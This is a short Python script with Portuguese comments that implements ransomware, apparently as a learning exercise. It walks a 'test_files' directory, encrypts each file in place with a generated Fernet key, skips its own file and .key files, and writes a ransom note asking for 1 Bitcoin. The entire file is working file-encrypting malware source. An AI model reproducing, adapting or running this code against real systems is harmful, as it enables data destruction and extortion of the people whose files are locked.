from cryptography.fernet import Fernet
import os

#1. Gerar uma chave de criptografia e salvar

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#1. Carregar a chave salva

def carregar_chaves():
    return open("chave.key", "rb").read()

#3. Criptografar um arquivo

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_criptografados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_criptografados)

#4. Encontrar arquivos para criptografar

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz,nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
        return lista

#5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA-ME.txt", "w") as file:
        file.write("Seus arquivos foram criptografados!\n Para descriptografá-los, envie 1 Bitcoin para o endereço XXXXXX e entre em contato")

#6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chaves()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografados!")

if __name__ == "__main__":
    main()